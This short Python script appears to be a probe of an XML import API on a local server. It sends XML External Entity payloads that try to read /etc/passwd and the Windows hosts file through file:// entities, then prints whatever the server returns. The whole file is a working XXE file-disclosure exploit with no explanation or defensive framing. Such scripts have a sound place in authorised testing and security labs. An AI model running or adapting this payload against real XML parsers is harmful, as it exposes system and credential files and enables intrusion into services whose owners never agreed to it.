import urllib.request, urllib.error, json
def post(xml):
    body = json.dumps({"xml": xml}).encode()
    r = urllib.request.Request('http://127.0.0.1:8890/api/import', data=body, method='POST', headers={'Content-Type': 'application/json'})
    try:
        with urllib.request.urlopen(r, timeout=6) as x:
            return x.status, x.read(900).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read(900).decode('utf-8', 'replace')
for target in ["file:///etc/passwd", "file:///C:/Windows/System32/drivers/etc/hosts"]:
    xml = f'<!DOCTYPE x [<!ENTITY e SYSTEM "{target}">]><x>&e;</x>'
    st, b = post(xml)
    print(f"--- {target} -> {st}")
    print(b[:600]); print()
